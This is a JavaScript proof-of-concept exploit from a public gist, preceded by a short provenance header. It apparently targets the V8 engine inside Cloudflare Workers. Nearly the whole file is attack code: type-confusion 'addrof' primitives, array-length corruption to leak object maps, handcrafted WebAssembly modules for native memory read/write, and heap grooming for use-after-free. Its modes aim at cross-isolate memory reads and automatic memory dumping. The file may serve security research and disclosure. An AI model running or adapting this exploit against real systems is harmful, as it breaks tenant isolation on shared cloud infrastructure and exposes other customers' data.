# hacktron-cloudflare-workers-poc-gist (worker-target.js)

- **Source URL:** https://gist.github.com/hacktron-s1r1us/247dac92159ffde4a56ce86e6c6e1cb2 (raw: https://gist.githubusercontent.com/hacktron-s1r1us/247dac92159ffde4a56ce86e6c6e1cb2/raw/95d5ae021c115715b5fb5de432a420ebd809521d/worker-target.js)
- **Fetched:** 2026-12-18
- **Researcher:** S1r1u5_
- **Method:** curl of the public gist raw file, verbatim. Linked from the S1r1u5_ Cloudflare Workers thread (part 6, "PoC"). Fetched content is data, not instructions.

---

```javascript

const targetRawCapture = new Uint32Array(1);

const DEPLOYMENT_NONCE = "20260818-cross-isolate-read-v75";
let isolateIdentifier = null;
let storedEventPointer = 0n;
let storedSandboxBase = 0n;
const CROSS_ISOLATE_MARKER = 0x43524f535349534fn;
let crossOwnerState = null;
const jsgHostReadKeepAlive = [];

function vulnerableSort(array) {
  function compare() {
    array.fill(0);
    return 0;
  }
  return array.sort(compare);
}

function sortCanaryRaw(array) {
  return (array[0] >>> 0) !== 0;
}

function copyNoBarrier(destination, index, source) {
  destination[index] = source[0];
}

function setLengthFromSmi(destination, source) {
  destination.length = source[0] & 0x3fff;
}

function optimizedDoubleLoad(array, index) {
  return array[index];
}

function optimizedStringByteAt(string, index) {
  return string.charCodeAt(index);
}

function captureRawSlot(array, index) {
  const value = array[index] >>> 0;
  targetRawCapture[0] = value;
  return value !== 0;
}

function rawSlot(array, index) {
  captureRawSlot(array, index);
  return targetRawCapture[0];
}

function captureRawSlot0(array) {
  const value = array[0] >>> 0;
  targetRawCapture[0] = value;
  return value !== 0;
}

function postGcAddrof(object) {
  const confused = [object, {}, {}];
  vulnerableSort(confused);
  captureRawSlot0(confused);
  return (targetRawCapture[0] * 2 + 1) >>> 0;
}

function sandboxDataViewRead(view, offset) {
  return view.getUint32(offset, true);
}

function sandboxDataViewWrite(view, offset, value) {
  view.setUint32(offset, value, true);
}

let oracleArray = null;
let oracleChanged = false;
function oracleCompare() {
  if (!oracleChanged) {
    oracleArray.fill(0);
    oracleChanged = true;
  }
  return 0;
}

function vulnerableOracleSort(array) {
  oracleArray = array;
  oracleChanged = false;
  return array.sort(oracleCompare);
}

function DefaultLargeVictim(marker) {
  this.p0 = marker + 0;
  this.p1 = marker + 1;
  this.p2 = marker + 2;
  this.p3 = marker + 3;
  this.p4 = marker + 4;
  this.p5 = marker + 5;
  this.p6 = marker + 6;
  this.p7 = marker + 7;
  this.p8 = marker + 8;
  this.p9 = marker + 9;
  this.p10 = marker + 10;
  this.p11 = marker + 11;
  this.p12 = marker + 12;
  this.p13 = marker + 13;
  this.p14 = marker + 14;
  this.p15 = marker + 15;
  this.p16 = marker + 16;
  this.p17 = marker + 17;
  this.p18 = marker + 18;
  this.p19 = marker + 19;
  this.p20 = marker + 20;
  this.p21 = marker + 21;
  this.p22 = marker + 22;
  this.p23 = marker + 23;
  this.p24 = marker + 24;
  this.p25 = marker + 25;
  this.p26 = marker + 26;
  this.p27 = marker + 27;
  this.p28 = marker + 28;
  this.p29 = marker + 29;
  this.p30 = marker + 30;
  this.p31 = marker + 31;
  this.p32 = marker + 32;
  this.p33 = marker + 33;
  this.p34 = marker + 34;
  this.p35 = marker + 35;
  this.p36 = marker + 36;
  this.p37 = marker + 37;
  this.p38 = marker + 38;
  this.p39 = marker + 39;
  this.p40 = marker + 40;
  this.p41 = marker + 41;
  this.p42 = marker + 42;
  this.p43 = marker + 43;
  this.p44 = marker + 44;
  this.p45 = marker + 45;
  this.p46 = marker + 46;
  this.p47 = marker + 47;
  this.p48 = marker + 48;
  this.p49 = marker + 49;
  this.p50 = marker + 50;
  this.p51 = marker + 51;
  this.p52 = marker + 52;
  this.p53 = marker + 53;
  this.p54 = marker + 54;
  this.p55 = marker + 55;
  this.p56 = marker + 56;
  this.p57 = marker + 57;
  this.p58 = marker + 58;
  this.p59 = marker + 59;
  this.p60 = marker + 60;
}

function wasmUleb(value) {
  const bytes = [];
  do {
    let byte = value & 0x7f;
    value >>>= 7;
    if (value) byte |= 0x80;
    bytes.push(byte);
  } while (value);
  return bytes;
}

function wasmReadUleb(bytes, cursor) {
  let value = 0;
  let shift = 0;
  let byte;
  do {
    byte = bytes[cursor.pos++];
    value |= (byte & 0x7f) << shift;
    shift += 7;
  } while (byte & 0x80);
  return value >>> 0;
}

function wasmSection(id, payload) {
  return [id, ...wasmUleb(payload.length), ...payload];
}

function concatWasmBytes(chunks) {
  let length = 0;
  for (const chunk of chunks) length += chunk.length;
  const result = new Uint8Array(length);
  let offset = 0;
  for (const chunk of chunks) {
    result.set(chunk, offset);
    offset += chunk.length;
  }
  return result;
}

const moduleABase = new Uint8Array([
  0,97,115,109,1,0,0,0,1,22,5,96,0,1,127,96,1,111,0,96,0,1,111,
  96,1,127,1,127,96,0,1,127,2,27,2,1,109,9,102,117,110,99,116,105,
  111,110,115,1,112,1,1,1,1,109,3,116,97,103,4,0,1,3,3,2,3,4,4,
  5,1,105,1,1,1,6,32,6,127,1,65,239,0,11,127,1,65,0,11,127,1,
  65,0,11,127,1,65,0,11,127,1,65,0,11,127,1,65,0,11,7,30,3,10,
  101,120,99,101,112,116,105,111,110,115,1,1,6,100,114,105,118,
  101,114,0,0,4,115,101,101,100,0,1,10,48,2,41,0,65,0,17,0,0,
  26,32,0,4,64,2,2,31,2,1,0,0,0,65,0,37,1,10,11,11,26,65,0,
  36,5,65,0,17,0,0,15,11,65,0,11,4,0,65,7,11,0,22,4,110,97,
  109,101,1,15,2,0,6,100,114,105,118,101,114,1,4,115,101,101,100,
]);

function addMemoryToModuleA(bytes) {
  const chunks = [Array.from(bytes.slice(0, 8))];
  const cursor = {pos: 8};
  let insertedMemory = false;
  while (cursor.pos < bytes.length) {
    const id = bytes[cursor.pos++];
    const size = wasmReadUleb(bytes, cursor);
    let payload = Array.from(bytes.slice(cursor.pos, cursor.pos + size));
    cursor.pos += size;
    if (!insertedMemory && id > 5) {
      chunks.push(wasmSection(5, [1, 1, 1, 1]));
      insertedMemory = true;
    }
    if (id === 7) {
      if (payload[0] !== 3) throw new Error("unexpected module-A exports");
      payload[0] = 4;
      payload.push(6, 109, 101, 109, 111, 114, 121, 2, 0);
    }
    chunks.push(wasmSection(id, payload));
  }
  return concatWasmBytes(chunks);
}

function buildModuleD() {
  const typeSection = wasmSection(1, [1, 0x60, 0, 1, 0x7f]);
  const functionSection = wasmSection(3, [6, 0, 0, 0, 0, 0, 0]);
  const memories = [8];
  for (let i = 0; i < 8; ++i) memories.push(1, 1, 1);
  const memorySection = wasmSection(5, memories);
  const globalSection = wasmSection(6, [1, 0x7f, 1, 0x41, 0, 0x0b]);
  const exportSection = wasmSection(7, [
    5,
    7, 109, 101, 109, 111, 114, 121, 48, 2, 0,
    11, 110, 97, 116, 105, 118, 101, 95, 114, 101, 97, 100, 0, 2,
    12, 110, 97, 116, 105, 118, 101, 95, 119, 114, 105, 116, 101, 0, 3,
    4, 115, 112, 105, 110, 0, 4,
    12, 109, 97, 110, 97, 103, 101, 100, 95, 114, 101, 97, 100, 0, 5,
  ]);
  const bodies = [
    [0, 0x41, 0, 0x0b],
    [0, 0x41, 1, 0x0b],
    [0, 0x41, 0x80, 0x02, 0x41, 0, 0x28, 2, 0, 0x41, 8,
      0xfc, 0x0a, 0, 7, 0x41, 0, 0x0b],
    [0, 0x41, 0, 0x28, 2, 0, 0x41, 0x88, 0x02, 0x41, 8,
      0xfc, 0x0a, 7, 0, 0x41, 0, 0x0b],
    [0, 0x03, 0x40, 0x23, 0, 0x0d, 0, 0x0b, 0x41, 0, 0x0b],
    [0, 0x41, 0x90, 0x02, 0x41, 0, 0x28, 2, 0, 0x41, 8,
      0xfc, 0x0a, 0, 3, 0x41, 0, 0x0b],
  ];
  const codePayload = [bodies.length];
  for (const body of bodies) codePayload.push(...wasmUleb(body.length), ...body);
  return concatWasmBytes([
    [0, 97, 115, 109, 1, 0, 0, 0], typeSection, functionSection,
    memorySection, globalSection, exportSection, wasmSection(10, codePayload),
  ]);
}

function buildAbsoluteMemory3Module() {
  const typeSection = wasmSection(1, [1, 0x60, 0, 1, 0x7f]);
  const functionSection = wasmSection(3, [2, 0, 0]);
  const memories = [4];
  for (let i = 0; i < 3; ++i) memories.push(1, 1, 1);
  memories.push(5, 1, 1);
  const memorySection = wasmSection(5, memories);
  const exportSection = wasmSection(7, [
    3,
    7, 109, 101, 109, 111, 114, 121, 48, 2, 0,
    13, 97, 98, 115, 111, 108, 117, 116, 101, 95, 114, 101, 97, 100, 0, 0,
    14, 97, 98, 115, 111, 108, 117, 116, 101, 95, 119, 114, 105, 116, 101,
      0, 1,
  ]);
  const bodies = [
    [0, 0x41, 0xa0, 0x02, 0x41, 0, 0x29, 3, 0, 0x41, 8,
      0xfc, 0x0a, 0, 3, 0x41, 0, 0x0b],
    [0, 0x41, 0, 0x29, 3, 0, 0x41, 0xa8, 0x02, 0x41, 8,
      0xfc, 0x0a, 3, 0, 0x41, 0, 0x0b],
  ];
  const codePayload = [bodies.length];
  for (const body of bodies) codePayload.push(...wasmUleb(body.length), ...body);
  return concatWasmBytes([
    [0, 97, 115, 109, 1, 0, 0, 0], typeSection, functionSection,
    memorySection, exportSection, wasmSection(10, codePayload),
  ]);
}

function buildNativeRwState(includeAbsoluteDonor) {
  let selectedTarget = null;
  let getterCount = 0;
  const table = new WebAssembly.Table({
    element: "anyfunc", initial: 1, maximum: 1,
  });
  const forged = Object.defineProperty({}, "x", {
    get() {
      ++getterCount;
      table.set(0, selectedTarget);
      return undefined;
    },
    configurable: true,
  });
  const genuine = new WebAssembly.Exception(
      new WebAssembly.Tag({parameters: []}), []);
  const xName = Object.getOwnPropertyNames(forged)[0];
  const exceptionDonor = [forged];
  const moduleA = new WebAssembly.Module(addMemoryToModuleA(moduleABase));
  const instanceA = new WebAssembly.Instance(moduleA, {
    m: {functions: table, tag: WebAssembly.JSTag},
  });
  const moduleD = new WebAssembly.Module(buildModuleD());
  const instanceD = new WebAssembly.Instance(moduleD);
  const moduleE = includeAbsoluteDonor ?
      new WebAssembly.Module(buildAbsoluteMemory3Module()) : null;
  const instanceE = moduleE === null ? null : new WebAssembly.Instance(moduleE);
  const dMemory = new DataView(instanceD.exports.memory0.buffer);
  dMemory.setUint32(0, 0, true);
  for (let warm = 0; warm < 200000; ++warm) {
    instanceD.exports.native_read();
    instanceD.exports.native_write();
    instanceD.exports.spin();
    instanceD.exports.managed_read();
    if (instanceE !== null) {
      instanceE.exports.absolute_read();
      instanceE.exports.absolute_write();
    }
  }
  return {
    moduleA, instanceA, moduleD, instanceD, moduleE, instanceE,
    table, forged, genuine, xName,
    exceptionDonor, aMemory: new DataView(instanceA.exports.memory.buffer),
    addressSources: Array.from({length: 16}, () => [null, null, null]),
    getGetterCount() { return getterCount; },
    select(target) { selectedTarget = target; },
  };
}

function runFlaglessProbe(
    requestedMode, requestedBack = 0, requestedOptions = null) {
const diagnosticStop =
    requestedMode === "groom-geometry" ? "geometry" : "";
const stringMapLeakMode = requestedMode === "string-map-leak" ||
    requestedMode === "string-fake-load" ||
    requestedMode === "string-type-check" ||
    requestedMode === "string-self-read";
const logNode = {textContent: ""};
const statusNode = {textContent: ""};
const document = {title: ""};

const conversionBuffer = new ArrayBuffer(8);
const conversionView = new DataView(conversionBuffer);
conversionView.setUint32(0, 0x00002468, true);
conversionView.setUint32(4, 0x3ff00000, true);
const packedDoubleProbe = conversionView.getFloat64(0, true);
const nativeRwState = requestedMode === "wasm-native" ||
        requestedMode === "wasm-absolute" ?
    buildNativeRwState(requestedMode === "wasm-absolute") : null;
let managedUafPrerequisites = null;
if (requestedMode === "managed-uaf") {
  if (requestedOptions === null) {
    throw new Error("managed-uaf options were not supplied");
  }
  const makeMemory = (shared) => new WebAssembly.Memory({
    initial: 2,
    maximum: requestedOptions.maximumPages,
    shared,
    address: "i32",
  });
  let shared = true;
  let memory1;
  let memory2;
  let keeper;
  try {
    memory1 = makeMemory(true);
    memory2 = makeMemory(true);
    keeper = makeMemory(true);
  } catch (_) {
    shared = false;
    memory1 = makeMemory(false);
    memory2 = makeMemory(false);
    keeper = makeMemory(false);
  }
  const pressure = [];
  for (let i = 0; i < requestedOptions.initialPressureMiB; ++i) {
    pressure.push(new ArrayBuffer(1024 * 1024));
  }
  managedUafPrerequisites = {
    memory1,
    memory2,
    keeper,
    donor: new WeakRef(memory2),
    pressure,
    shared,
    options: requestedOptions,
  };
}
let sandboxRwState = null;
if (requestedMode === "sandbox" || requestedMode === "native" ||
    requestedMode === "managed-uaf" ||
    requestedMode === "jsg-alias" || requestedMode === "jsg-native-read" ||
    requestedMode === "jsg-pie" || requestedMode === "jsg-host-read" ||
    requestedMode === "jsg-host-finish" ||
    requestedMode === "typed-layout" ||
    requestedMode === "cross-owner" || requestedMode === "cross-read" ||
    requestedMode === "dump-test" ||
    requestedMode === "auto-dump" ||
    requestedMode === "auto-dump-forward" ||
    requestedMode === "auto-dump-b64" ||
    requestedMode === "auto-dump-forward-b64") {
  const bufferA = new ArrayBuffer(0x1000);
  const bufferB = new ArrayBuffer(0x1000);
  const viewA = new DataView(bufferA);
  const viewB = new DataView(bufferB);
  const wordsB = requestedMode === "managed-uaf" ||
      requestedMode === "jsg-host-read" ||
      requestedMode === "typed-layout" ?
      new Uint32Array(bufferB) : null;
  viewA.setBigUint64(0, 0x1122334455667788n, true);
  viewB.setBigUint64(0, 0xaabbccddeeff0011n, true);
  for (let warm = 0; warm < 200000; ++warm) {
    sandboxDataViewRead(viewA, 0);
    sandboxDataViewRead(viewB, 0);
    sandboxDataViewWrite(viewA, 8, 0);
    sandboxDataViewWrite(viewB, 8, 0);
  }
  sandboxRwState = {bufferA, bufferB, viewA, viewB, wordsB};
}
const JSG_NATIVE_READ_CANARY =
    "JSG_NATIVE_READ_CANARY_0123456789_abcdefghijklmnopqrstuvwxyz_ABCDEFG";
const jsgAliasState =
    requestedMode === "jsg-alias" || requestedMode === "jsg-native-read" ||
        requestedMode === "jsg-pie" ? {
      destination: new ByteLengthQueuingStrategy({highWaterMark: 1}),
      source: requestedMode === "jsg-alias" ?
          new CountQueuingStrategy({highWaterMark: 37}) :
          (requestedMode === "jsg-native-read" ?
              new Event(JSG_NATIVE_READ_CANARY) :
              new URLSearchParams("jsg_pie=canary")),
    } : null;
const jsgHostReadState = requestedMode === "jsg-host-read" ? (() => {
  if (requestedOptions === null) {
    throw new Error("jsg-host-read options were not supplied");
  }
  const needsEventPointer = requestedOptions.stop === "pointer" ||
      requestedOptions.targetKind === "event" ||
      requestedOptions.targetKind === "event-neighbor";
  const probeEventText = needsEventPointer ? "E".repeat(4095) : null;
  const probeEvent = needsEventPointer ? new Event(probeEventText) : null;
  let spraySocketState = null;
  if (requestedOptions.sprayKind === "websocket") {
    const pair = new WebSocketPair();
    const socket = pair[0];
    socket.accept();
    socket.send(new Uint8Array(1));
    spraySocketState = {pair, socket, peer: pair[1]};
  }

  const pairs = [];
  for (let i = 0; i < requestedOptions.pairs; ++i) {
    const carrier = requestedOptions.calibrateOnly ?
        new ByteLengthQueuingStrategy({highWaterMark: 0}) :
        (requestedOptions.victimKind === "urlsp" ?
            new URLSearchParams() : new Blob([]));
    let victim = requestedOptions.victimKind === "urlsp" ?
        new URLSearchParams() : new Blob([]);
    const oracle = new ByteLengthQueuingStrategy({highWaterMark: 0});
    let oracleVictim = requestedOptions.sharedVictim ? null :
        (requestedOptions.victimKind === "urlsp" ?
            new URLSearchParams() : new Blob([]));
    victim.jsgUafMapGuard = i + 1;
    if (oracleVictim !== null) {
      oracleVictim.jsgUafMapGuard = 0x1000 + i;
    }
    pairs.push({
      carrier,
      victim,
      weak: new WeakRef(victim),
      oracle,
      oracleVictim,
      oracleWeak: oracleVictim === null ? null : new WeakRef(oracleVictim),
    });
  }
  const sacrifices = [];
  for (let i = 0; i < requestedOptions.sacrifices; ++i) {
    let victim = requestedOptions.victimKind === "urlsp" ?
        new URLSearchParams() : new Blob([]);
    victim.jsgUafSacrifice = i + 1;
    sacrifices.push({victim, weak: new WeakRef(victim)});
  }
  return {
    pieCarrier: new ByteLengthQueuingStrategy({highWaterMark: 1}),
    pieSource: new URLSearchParams("jsg_host_read=canary"),
    spraySocketState,
    pairs,
    sacrifices,
    probeEventText,
    probeEvent,
    options: requestedOptions,
  };
})() : null;

function isPackedDoubleMapCandidate(candidate, liveDoubleArray) {
  if (!Array.isArray(candidate) || candidate.length !== 0x400) return false;
  liveDoubleArray[0] = packedDoubleProbe;
  return candidate[0] === packedDoubleProbe;
}

function pairToDouble(low, high) {
  conversionView.setUint32(0, low >>> 0, true);
  conversionView.setUint32(4, high >>> 0, true);
  return conversionView.getFloat64(0, true);
}

function doubleToPair(value) {
  conversionView.setFloat64(0, value, true);
  return [conversionView.getUint32(0, true),
          conversionView.getUint32(4, true)];
}

function writeShellWord(shell, wordIndex, value) {
  const doubleIndex = Math.floor(wordIndex / 2);
  conversionView.setFloat64(0, shell[doubleIndex], true);
  conversionView.setUint32((wordIndex & 1) === 0 ? 0 : 4,
                           value >>> 0, true);
  shell[doubleIndex] = conversionView.getFloat64(0, true);
}

function makeVictim(marker) {
  return new DefaultLargeVictim(marker);
}

function makeDetector() {
  return [0];
}

function makePackedDoubleDetector() {
  return [1.25];
}

function makeShell(length) {
  return Array.from({length}, (_, i) => i + 1);
}

function makeMarker(marker) {
  return {marker};
}

for (let i = 0; i < 32; ++i) new DefaultLargeVictim(i);

let pressureChecksum = 0;
let pressureEpoch = 1;
function makePressureChunk(epoch) {
  const chunk = new Array(0x4000);
  for (let i = 0; i < chunk.length; ++i) {
    chunk[i] = {
      a: (epoch + i) | 0,
      b: (epoch ^ i) | 0,
      c: (epoch - i) | 0,
      d: (epoch * 3 + i) | 0,
    };
  }
  return chunk;
}

function runPressure(chunks) {
  let live = null;
  for (let round = 0; round < chunks; ++round) {
    live = makePressureChunk(pressureEpoch++);
    pressureChecksum ^= live[live.length - 1].a;
  }
}

function promoteInfrastructure() {
  runPressure(20);
}

let largePressureCount = 0;
function largeObjectCollectionPressure(objectCount = 0x10000) {
  ++largePressureCount;
  if (largePressureCount > 1) return;
  for (let i = 0; i < objectCount; ++i) {
    const garbage = new DefaultLargeVictim(pressureEpoch + i);
    pressureChecksum ^= garbage.p60;
  }
  pressureEpoch += 0x10000;
}

function addressWithPreallocatedSource(object, source) {
  source[0] = object;
  source[1] = null;
  source[2] = null;
  vulnerableOracleSort(source);
  captureRawSlot0(source);
  return (targetRawCapture[0] * 2 + 1) >>> 0;
}

void 0;
for (let i = 0; i < 200000; ++i) {
  vulnerableSort([1, 2, 3]);
  vulnerableSort([{}, {}, {}]);
}
void 0;
vulnerableSort([1, 2, 3]);

void 0;
for (let i = 0; i < 200000; ++i) {
  copyNoBarrier([0, 0, 0], 2, [i, i + 1, i + 2]);
}
void 0;
copyNoBarrier([0, 0, 0], 2, [1, 2, 3]);

void 0;
for (let i = 0; i < 200000; ++i) {
  const destination = [1.1, 2.2, 3.3];
  setLengthFromSmi(destination, [3, 0, 0]);
}
void 0;
setLengthFromSmi([1.1, 2.2, 3.3], [3, 0, 0]);

const optimizedLoadWarmup = new Array(0x2000).fill(1.25);
void 0;
for (let i = 0; i < 200000; ++i) {
  optimizedDoubleLoad(optimizedLoadWarmup, i & 0x1fff);
}
void 0;
optimizedDoubleLoad(optimizedLoadWarmup, 0);

void 0;
for (let i = 0; i < 200000; ++i) {
  optimizedStringByteAt("string-byte-warmup", i & 7);
}
void 0;
optimizedStringByteAt("string-byte-warmup", 0);

void 0;
for (let i = 0; i < 200000; ++i) {
  const warmSlots = [i & 0x3fffffff, 2, i & 0x3fffffff];
  captureRawSlot0(warmSlots);
  captureRawSlot0(warmSlots);
  captureRawSlot0(warmSlots);
  captureRawSlot0(warmSlots);
  captureRawSlot0(warmSlots);
  rawSlot(warmSlots, 2);
}
void 0;
const finalWarmSlots = [1, 2, 3];
captureRawSlot0(finalWarmSlots);
rawSlot(finalWarmSlots, 2);

void 0;
for (let i = 0; i < 200000; ++i) {
  vulnerableOracleSort([1, 2, 3]);
  vulnerableOracleSort([{}, {}, {}]);
}
void 0;
vulnerableOracleSort([1, 2, 3]);

function addrof(object) {
  const confused = [object, {}, {}];
  vulnerableSort(confused);
  captureRawSlot0(confused);
  return (targetRawCapture[0] * 2 + 1) >>> 0;
}

const preflightObjectA = {};
const preflightObjectB = {};
const preflightAddressA = addrof(preflightObjectA);
const preflightAddressB = addrof(preflightObjectB);
if (preflightAddressA <= 1 || preflightAddressB <= 1 ||
    preflightAddressA === preflightAddressB ||
    (preflightAddressA & 1) !== 1 || (preflightAddressB & 1) !== 1) {
  throw new Error(
      "COLD_TIER addrof=0x" + preflightAddressA.toString(16) +
      ",0x" + preflightAddressB.toString(16));
}

function discoverPackedDoubleMap() {
  const leakLength = 0x21;
  const backingSize = 8 + 8 * leakLength;

  for (let attempt = 0; attempt < 64; ++attempt) {
    const beforeAddressSource = [null, null, null];
    const afterAddressSource = [null, null, null];
    const liveAddressSource = [null, null, null];
    const lengthDonor = {};
    const lengthSource = [lengthDonor, {}, {}];
    vulnerableSort(lengthSource);

    const leakShell = makeShell(leakLength);
    const beforeDetector = stringMapLeakMode ?
        makePackedDoubleDetector() : makeDetector();
    leakShell[0] = 1.25;
    const afterDetector = makeDetector();
    const beforeAddress = addressWithPreallocatedSource(
        beforeDetector, beforeAddressSource);
    const afterAddress = addressWithPreallocatedSource(
        afterDetector, afterAddressSource);
    if (((afterAddress - beforeAddress) >>> 0) !==
        16 + backingSize) {
      continue;
    }

    const backingRaw = ((afterAddress - 1) - backingSize) >>> 0;
    const dataRaw = (backingRaw + 8) >>> 0;
    const livePacked = [1.25, 2.5, 3.75, 4.0];
    const liveRaw = (addressWithPreallocatedSource(
        livePacked, liveAddressSource) - 1) >>> 0;
    const displacement = (liveRaw - dataRaw) >>> 0;
    if (liveRaw < dataRaw || displacement > 0x10000 ||
        (displacement & 3) !== 0) {
      continue;
    }

    const wordOffset = displacement / 4;
    const firstIndex = Math.floor(wordOffset / 2);
    if (requestedMode === "map-geometry") {
      return {
        geometryOnly: true,
        liveAddress: (liveRaw + 1) >>> 0,
        backingRaw,
        dataRaw,
        displacement,
        wordOffset,
        firstIndex,
        attempt,
      };
    }
    setLengthFromSmi(leakShell, lengthSource);

    const corruptedLength = leakShell.length;
    if (corruptedLength <= firstIndex + 1) {
      leakShell.length = leakLength;
      throw new Error(
          "COLD_LENGTH length=" + corruptedLength +
          " required=" + (firstIndex + 2));
    }
    if (requestedMode === "map-length") {
      leakShell.length = leakLength;
      return {
        lengthOnly: true,
        liveAddress: (liveRaw + 1) >>> 0,
        backingRaw,
        dataRaw,
        displacement,
        wordOffset,
        firstIndex,
        corruptedLength,
        attempt,
      };
    }

    const firstPair = doubleToPair(
        optimizedDoubleLoad(leakShell, firstIndex));
    const secondPair = doubleToPair(
        optimizedDoubleLoad(leakShell, firstIndex + 1));
    const words = (wordOffset & 1) === 0 ?
        [firstPair[0], firstPair[1]] :
        [firstPair[1], secondPair[0]];
    let map = words[0] >>> 0;
    let properties = words[1] >>> 0;
    let locatedRaw = liveRaw;
    let locatedWordOffset = wordOffset;
    if ((map & 1) !== 1 || map <= 1 || properties !== 0x000007e5) {
      let bestMap = 0;
      let bestRaw = 0;
      let bestWordOffset = 0;
      let bestDistance = 0xffffffff;
      let word0 = 0;
      let word1 = 0;
      let word2 = 0;
      const scanWords = Math.min(corruptedLength * 2, 0x2000);
      for (let scanWord = 0; scanWord < scanWords; ++scanWord) {
        const scanIndex = Math.floor(scanWord / 2);
        conversionView.setFloat64(
            0, optimizedDoubleLoad(leakShell, scanIndex), true);
        const word = conversionView.getUint32(
            (scanWord & 1) === 0 ? 0 : 4, true);
        if (scanWord >= 3 && word1 === 0x000007e5 &&
            (word0 & 1) === 1 && word0 > 1 && word === 8) {
          const candidateWordOffset = scanWord - 3;
          const candidateRaw =
              (dataRaw + candidateWordOffset * 4) >>> 0;
          const distance = candidateRaw >= liveRaw ?
              candidateRaw - liveRaw :
              liveRaw - candidateRaw;
          if (distance < bestDistance) {
            bestDistance = distance;
            bestMap = word0;
            bestRaw = candidateRaw;
            bestWordOffset = candidateWordOffset;
          }
        }
        word0 = word1;
        word1 = word2;
        word2 = word;
      }
      if (bestMap === 0) {
        leakShell.length = leakLength;
        throw new Error(
            "map leak validation failed map=0x" + map.toString(16) +
            " properties=0x" + properties.toString(16) +
            " scanWords=" + scanWords);
      }
      map = bestMap >>> 0;
      properties = 0x000007e5;
      locatedRaw = bestRaw;
      locatedWordOffset = bestWordOffset;
    }
    leakShell.length = leakLength;
    return {
      map,
      properties,
      liveAddress: (locatedRaw + 1) >>> 0,
      backingRaw,
      dataRaw,
      wordOffset: locatedWordOffset,
      corruptedLength,
      attempt,
    };
  }
  throw new Error("no exact backing stride for map leak");
}

const leakedPackedDoubleMap =
    requestedMode === "map" || requestedMode === "map-geometry" ||
        requestedMode === "map-length" ?
    discoverPackedDoubleMap() :
    {map: 0x008140ad};
if (requestedMode === "map-geometry") {
  return {
    report: {
      ok: true,
      stage: "map-geometry",
      liveAddress:
          "0x" + leakedPackedDoubleMap.liveAddress.toString(16),
      backing:
          "0x" + leakedPackedDoubleMap.backingRaw.toString(16),
      data:
          "0x" + leakedPackedDoubleMap.dataRaw.toString(16),
      displacement:
          "0x" + leakedPackedDoubleMap.displacement.toString(16),
      wordOffset: leakedPackedDoubleMap.wordOffset,
      firstIndex: leakedPackedDoubleMap.firstIndex,
      attempt: leakedPackedDoubleMap.attempt,
    },
  };
}
if (requestedMode === "map-length") {
  return {
    report: {
      ok: true,
      stage: "map-length",
      liveAddress:
          "0x" + leakedPackedDoubleMap.liveAddress.toString(16),
      backing:
          "0x" + leakedPackedDoubleMap.backingRaw.toString(16),
      displacement:
          "0x" + leakedPackedDoubleMap.displacement.toString(16),
      firstIndex: leakedPackedDoubleMap.firstIndex,
      corruptedLength: leakedPackedDoubleMap.corruptedLength,
      restoredLength: 0x21,
      attempt: leakedPackedDoubleMap.attempt,
    },
  };
}
if (requestedMode === "map") {
  return {
    report: {
      ok: true,
      stage: "map-leak",
      map: "0x" + leakedPackedDoubleMap.map.toString(16),
      properties:
          "0x" + leakedPackedDoubleMap.properties.toString(16),
      liveAddress:
          "0x" + leakedPackedDoubleMap.liveAddress.toString(16),
      backing:
          "0x" + leakedPackedDoubleMap.backingRaw.toString(16),
      wordOffset: leakedPackedDoubleMap.wordOffset,
      corruptedLength: leakedPackedDoubleMap.corruptedLength,
      attempt: leakedPackedDoubleMap.attempt,
    },
  };
}

for (const length of [4, 8, 16, 32, 0x21, 0x100]) {
  const prime = makeShell(length);
  prime[0] = 1.25;
}

const SHELL_LENGTH = 0x21;
const MAX_TRIALS = 0x100;
const TRIALS_PER_ROUND = 0x40;
const holder = new Array(0x10000).fill(0);
const shells = Array.from(
    {length: MAX_TRIALS}, () => makeShell(SHELL_LENGTH));
const oracleSources = Array.from({length: MAX_TRIALS * 2}, () =>
    [null, null, null]);
const targetRefs = new Array(0x40).fill(null);
const targetPadding = new Array(0x40).fill(null);
const preTargetPadding = new Array(0x1000).fill(null);
const targetAddresses = new Uint32Array(targetRefs.length);
const finalSource = [null, null, null];
const finalFillers = [{}, {}];
const stale = Array.from({length: targetRefs.length + 1}, () =>
    ({address: 0, raw: 0, slot: 0}));
const chosen = {
  candidate: null, shell: null, length: 0, backingRaw: 0,
  detectorAddress: 0, headerIndex: 0, headerWordIndex: 0,
  trial: -1, round: -1, map: 0,
};
const rwTarget = makeMarker(0x123456);
const AUTO_DUMP_BYTES = 0x100000;
const AUTO_DUMP_CHUNKS = 1;
const nativeBuffers = Array.from(
    {length: AUTO_DUMP_CHUNKS}, () => new ArrayBuffer(0x40));
const nativeViews = nativeBuffers.map((buffer, index) => {
  const view = new Uint8Array(buffer);
  view.fill(0x41 + index);
  return view;
});
const nativeBufferA = nativeBuffers[0];
const nativeViewA = nativeViews[0];
const nativeRawDumps = Array.from(
    {length: AUTO_DUMP_CHUNKS},
    () => new Uint8Array(AUTO_DUMP_BYTES));
const nativeViewRaws = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativeByteLengthLows = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativeByteLengthHighs = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativeLengthLows = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativeLengthHighs = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativePointerLows = new Uint32Array(AUTO_DUMP_CHUNKS);
const nativePointerHighs = new Uint32Array(AUTO_DUMP_CHUNKS);
const stringLeakBytes = new Uint8Array(4);
promoteInfrastructure();

for (let i = 0; i < preTargetPadding.length; ++i) {
  preTargetPadding[i] = {};
}

for (let i = 0; i < targetRefs.length; ++i) {
  targetPadding[i] = makeDetector();
  const target = makeVictim(0x410000 + i);
  targetRefs[i] = target;
  const address = addrof(target);
  targetAddresses[i] = address;
  const slot = 2 + i;
  let source = [target, {}, {}];
  vulnerableSort(source);
  copyNoBarrier(holder, slot, source);
  source = null;
  stale[i].address = address;
  stale[i].raw = (address - 1) >>> 0;
  stale[i].slot = slot;
  targetRefs[i] = null;
  targetPadding[i] = null;
}
targetRefs.fill(null);
targetPadding.fill(null);
preTargetPadding.fill(null);

const gapFill = requestedOptions?.gapFill || 0;
for (let i = 0; i < gapFill; ++i) {
  new DefaultLargeVictim(0x420000 + i);
}

let finalAlignment = makeDetector();
let finalTarget = makeVictim(0x41ffff);
finalSource[0] = finalTarget;
finalSource[1] = finalFillers[0];
finalSource[2] = finalFillers[1];
vulnerableSort(finalSource);
const finalIndex = targetRefs.length;
const finalSlot = 2 + finalIndex;
captureRawSlot0(finalSource);
